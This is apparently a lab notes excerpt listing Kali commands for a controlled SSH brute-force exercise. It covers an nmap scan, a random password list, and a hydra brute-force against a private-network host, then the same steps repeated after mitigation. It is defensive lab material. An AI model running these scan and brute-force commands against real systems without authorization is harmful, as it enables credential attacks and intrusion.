## Attacker (Kali) commands

Generate a randomized password list (100 entries) for controlled testing:
for i in {1..100}; do openssl rand -base64 6; done > passwords.txt
wc -l passwords.txt
head passwords.txt

# Baseline scan:

nmap -sS -p 22 192.168.110.100

# Brute-force simulation:

hydra -l analyst -P passwords.txt -t 4 ssh://192.168.110.100

# Post-mitigation validation:

nmap -sS -p 22 192.168.110.100
ssh analyst@192.168.110.100
hydra -l analyst -P passwords.txt -t 4 ssh://192.168.110.100
